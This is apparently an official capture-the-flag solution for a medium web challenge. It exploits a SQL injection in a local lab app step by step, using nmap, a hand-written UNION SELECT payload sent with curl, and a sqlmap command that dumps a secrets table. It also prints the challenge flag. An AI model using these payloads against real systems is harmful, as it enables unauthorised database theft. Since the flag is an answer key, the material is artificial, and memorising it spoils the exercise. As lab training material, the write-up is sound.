# Solution — 03-web / medium

**Given to you:** `problem/03-web/medium/` → `problem.md`, `app.py`, `start-site.sh`

### Step 1 — Copy the provided files into the lab working area

**Command**
```bash
cd /home/azureuser/hackathon-national-cyber-drill-2026
mkdir -p lab/workspace/web-med
cp problem/03-web/medium/app.py lab/workspace/web-med/
```

### Step 2 — Start the lab and open TWO shells inside it

**Command (Shell A — runs the target, leave it running)**
```bash
./lab/lab.sh up
./lab/lab.sh shell
cd ~/workspace/web-med
python3 app.py
```

**Command (Shell B — the attack shell)**
```bash
./lab/lab.sh shell
```

### Step 3 — Confirm the service (nmap)

**Command**
```bash
nmap -sV -p 5000 127.0.0.1
```

**Expected output**
```
5000/tcp open  http    Werkzeug httpd 3.1.9 (Python ...)
```

### Step 4 — Eyeball the endpoint (curl)

**Command**
```bash
curl -s "http://127.0.0.1:5000/product?id=1"
```

**Expected output**
```
<h1>Product</h1><ul><li>Widget - $9.99</li></ul>
```
A single numeric parameter that reflects a database row — a prime SQLi candidate.

### Step 5 — (Optional) Prove the injection by hand (curl)

**Command**
```bash
curl -s "http://127.0.0.1:5000/product?id=-1%20UNION%20SELECT%20flag,2%20FROM%20secrets"
```

**Expected output**
```
<h1>Product</h1><ul><li>NCD2026{un10n_b4s3d_sql1_dump} - $2</li></ul>
```

### Step 6 — Automate detection + dump with sqlmap

**Command**
```bash
sqlmap -u "http://127.0.0.1:5000/product?id=1" --batch --dump -T secrets
```

**Expected output**
```
Database: <current>
Table: secrets
[1 entry]
+----+--------------------------------+
| id | flag                           |
+----+--------------------------------+
| 1  | NCD2026{un10n_b4s3d_sql1_dump} |
+----+--------------------------------+
```

### Step 7 — Stop the target

Back in Shell A, press `Ctrl-C`.

### Flag

```
NCD2026{un10n_b4s3d_sql1_dump}
```
